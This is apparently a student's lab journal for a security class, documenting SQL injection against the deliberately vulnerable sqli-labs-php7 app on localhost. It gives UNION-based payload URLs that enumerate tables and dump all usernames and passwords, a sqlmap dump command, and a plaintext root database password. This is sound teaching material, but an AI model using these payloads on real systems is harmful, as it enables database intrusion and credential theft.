<html>
<body>
<!--StartFragment--><html><head></head><body><h1>Class Activity 9.1 — SQL Injection Review Journal</h1>
<p>SQL Injection (SQLi) is a web security vulnerability that allows an attacker to interfere with the queries an application makes to its database. By injecting malicious SQL code into input fields or URL parameters, an attacker can read, modify, or delete data they are not authorized to access.</p>
<p>This lab used <strong>sqli-labs-php7</strong>, a deliberately vulnerable PHP application, running on a local PHP web server at <code>http://127.0.0.1:8090</code>. We targeted <strong>Less-1</strong>, a classic string-based SQL injection challenge.</p>
<hr>
<h2>Environment Setup</h2>
<h3>Starting the Web Server</h3>
<pre><code class="language-bash">cd /home/champuser/SEC335/mysql/sqli-labs-php7
sudo php -S 127.0.0.1:8090 -t .
</code></pre>
<p>This starts a PHP development server on localhost port 8090, serving the sqli-labs application. This terminal must remain open and running the entire time.</p>
<h3>Starting MariaDB</h3>
<pre><code class="language-bash">sudo systemctl start mysql
</code></pre>
<p>MariaDB (MySQL-compatible) must be running for the PHP application to query the database.</p>
<h3>Database Credentials (db-creds.inc)</h3>
<pre><code class="language-php">$dbuser = 'root';
$dbpass = 'Ch@mpl@1n!25';
$dbname = "security";
$host   = 'localhost';
</code></pre>
<p>Located at: <code>/home/champuser/SEC335/mysql/sqli-labs-php7/sql-connections/db-creds.inc</code></p>
<h3>Setting Up the Security Database</h3>
<p>The <code>security</code> database was not auto-created, so it was created manually:</p>
<pre><code class="language-bash">sudo mysql -u root -p
</code></pre>
<pre><code class="language-sql">use security;

CREATE TABLE users (
  id int(3) NOT NULL AUTO_INCREMENT,
  username varchar(20) NOT NULL,
  password varchar(40) NOT NULL,
  PRIMARY KEY (id)
);

INSERT INTO users VALUES
(1,'Dumb','Dumb'),
(2,'Angelina','I-kill-you'),
(3,'Dummy','p@ssword'),
(4,'secure','crappy'),
(5,'stupid','stupidity'),
(6,'superman','genious'),
(7,'batman','mob!le'),
(8,'admin','admin'),
(9,'admin1','admin1'),
(10,'admin2','admin2'),
(11,'admin3','admin3'),
(12,'dhakkan','dumbo'),
(14,'admin4','admin4');
</code></pre>
<h3>PHP Compatibility Fixes</h3>
<p>The lab was written for older PHP with <code>mysql_*</code> functions, which were removed in PHP 7+. The following fixes were applied to <code>Less-1/index.php</code>:</p>
<p><strong>Changed:</strong></p>
<pre><code class="language-php">$result = mysql_query($sql);
$row    = mysql_fetch_array($result);
</code></pre>
<p><strong>To:</strong></p>
<pre><code class="language-php">$result = mysqli_query($con1, $sql);
$row    = mysqli_fetch_array($result);
</code></pre>
<p>A debug line was also added to display the raw SQL query on screen:</p>
<pre><code class="language-php">printf("&lt;br&gt;raw_sql: %s&lt;br&gt;", $sql);
</code></pre>
<p>This made it easy to see exactly what SQL was being executed during each injection attempt.</p>
<hr>
<h2>How Less-1 Works</h2>
<p>The vulnerable PHP code builds a SQL query directly from user input with no sanitization:</p>
<pre><code class="language-php">$id  = $_GET['id'];
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
</code></pre>
<p>When we visit <code>?id=1</code>, the query becomes:</p>
<pre><code class="language-sql">SELECT * FROM users WHERE id='1' LIMIT 0,1
</code></pre>
<p>Because the input is placed directly into the query with no escaping, we can break out of the string with a single quote <code>'</code> and inject our own SQL.</p>
<hr>
<h2>Deliverable 1 — Display Login Name and Password for an Arbitrary User</h2>
<p><strong>URL:</strong></p>
<pre><code>http://127.0.0.1:8090/Less-1/?id=1
</code></pre>
<p><strong>What it does:</strong> Retrieves user #1 from the database. Change <code>id=2</code>, <code>id=3</code>, etc. to get different users.</p>
<p><strong>SQL executed:</strong></p>
<pre><code class="language-sql">SELECT * FROM users WHERE id='1' LIMIT 0,1
</code></pre>
<p><strong>Result:</strong> Displays <code>Login name: Dumb</code> and <code>Password: Dumb</code></p>
<hr>
<h2>Deliverable 2 — Error Condition When Too Many Columns Are Specified</h2>
<p><strong>URL:</strong></p>
<pre><code>http://127.0.0.1:8090/Less-1/?id=1' union all select 1,2,3,4 --+
</code></pre>
<p><strong>What it does:</strong> Attempts a UNION SELECT with 4 columns. Since the original query only returns 3 columns, MySQL throws an error.</p>
<p><strong>SQL executed:</strong></p>
<pre><code class="language-sql">SELECT * FROM users WHERE id='1' UNION ALL SELECT 1,2,3,4 --+' LIMIT 0,1
</code></pre>
<p><strong>Result:</strong> <code>Fatal error: The used SELECT statements have a different number of columns</code></p>
<p><strong>Why this matters:</strong> This error tells us the original table has exactly 3 columns. We now know to use <code>SELECT 1,2,3</code> in our UNION injections.</p>
<hr>
<h2>Deliverable 3 — UNION SELECT Displaying Custom Login Name and Password</h2>
<p><strong>URL:</strong></p>
<pre><code>http://127.0.0.1:8090/Less-1/?id=-1' union all select 1,'YourName','YourPassword' --+
</code></pre>
<p><strong>What it does:</strong> Sets <code>id=-1</code> so the real query returns no rows, then injects a UNION that returns our own values in the username and password columns.</p>
<p><strong>SQL executed:</strong></p>
<pre><code class="language-sql">SELECT * FROM users WHERE id='-1' UNION ALL SELECT 1,'YourName','YourPassword' --+
</code></pre>
<p><strong>Result:</strong> Displays whatever name and password you put in — proving we control the output.</p>
<p><strong>Key technique:</strong> Using <code>id=-1</code> (an ID that doesn't exist) forces only the injected UNION row to display.</p>
<hr>
<h2>Deliverable 4 — UNION Displaying MySQL User and Database Name</h2>
<p><strong>URL:</strong></p>
<pre><code>http://127.0.0.1:8090/Less-1/?id=-1' union all select 1,user(),database() --+
</code></pre>
<p><strong>What it does:</strong> Uses MySQL built-in functions <code>user()</code> and <code>database()</code> to reveal who MySQL is running as and which database is active.</p>
<p><strong>SQL executed:</strong></p>
<pre><code class="language-sql">SELECT * FROM users WHERE id='-1' UNION ALL SELECT 1,user(),database()--+
</code></pre>
<p><strong>Result:</strong> Displays the MySQL username (e.g., <code>root@localhost</code>) and database name (<code>security</code>)</p>
<p><strong>Why this matters:</strong> This is valuable reconnaissance — knowing the database name lets us query <code>information_schema</code> to enumerate tables.</p>
<hr>
<h2>Deliverable 5 — UNION Dumping All Tables in the Current Database</h2>
<p><strong>URL:</strong></p>
<pre><code>http://127.0.0.1:8090/Less-1/?id=-1' union all select 1,GROUP_CONCAT(table_name),3 from information_schema.tables where table_schema=database()--+
</code></pre>
<p><strong>What it does:</strong> Queries the <code>information_schema.tables</code> system table to list every table in the <code>security</code> database. <code>GROUP_CONCAT</code> combines all table names into one output field.</p>
<p><strong>SQL executed:</strong></p>
<pre><code class="language-sql">SELECT * FROM users WHERE id='-1'
UNION ALL SELECT 1,GROUP_CONCAT(table_name),3
FROM information_schema.tables
WHERE table_schema=database()--+
</code></pre>
<p><strong>Result:</strong> Displays all table names in the security database (e.g., <code>users</code>)</p>
<p><strong>Key concept:</strong> <code>information_schema</code> is a built-in MySQL database that contains metadata about all other databases, tables, and columns — a goldmine for attackers doing enumeration.</p>
<hr>
<h2>Deliverable 6 — UNION Dumping All Usernames and Passwords</h2>
<p><strong>URL:</strong></p>
<pre><code>http://127.0.0.1:8090/Less-1/?id=-1' union all select 1,GROUP_CONCAT(username,':',password),3 from users--+
</code></pre>
<p><strong>What it does:</strong> Dumps every row from the <code>users</code> table, combining username and password separated by <code>:</code> into one display field.</p>
<p><strong>SQL executed:</strong></p>
<pre><code class="language-sql">SELECT * FROM users WHERE id='-1'
UNION ALL SELECT 1,GROUP_CONCAT(username,':',password),3
FROM users--+
</code></pre>
<p><strong>Result:</strong> All 13 username:password pairs displayed on screen.</p>
<hr>
<h2>Deliverable 7 — Automated Exploitation with sqlmap</h2>
<h3>Setup</h3>
<p>sqlmap was cloned into the mysql directory:</p>
<pre><code class="language-bash">cd /home/champuser/SEC335/mysql
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
cd sqlmap-dev
</code></pre>
<h3>Command Used</h3>
<pre><code class="language-bash">python sqlmap.py -u "http://127.0.0.1:8090/Less-1?id=1" -p id -D security -T users --columns --dump --level=2 --risk=2
</code></pre>
<h3>Flag Explanations</h3>

Flag | Meaning
-- | --
-u "..." | Target URL to test
-p id | Forces sqlmap to focus on the id parameter
-D security | Specifies the target database name
-T users | Specifies the target table name
--columns | Lists column names in the target table
--dump | Extracts all rows from the table, not just structure
--level=2 | Medium difficulty — tests more payloads than default
--risk=2 | Intermediate enumeration — includes slightly riskier tests


<hr>
<p><em>Lab completed: March 31, 2026</em></p></body></html><!--EndFragment-->
</body>
</html>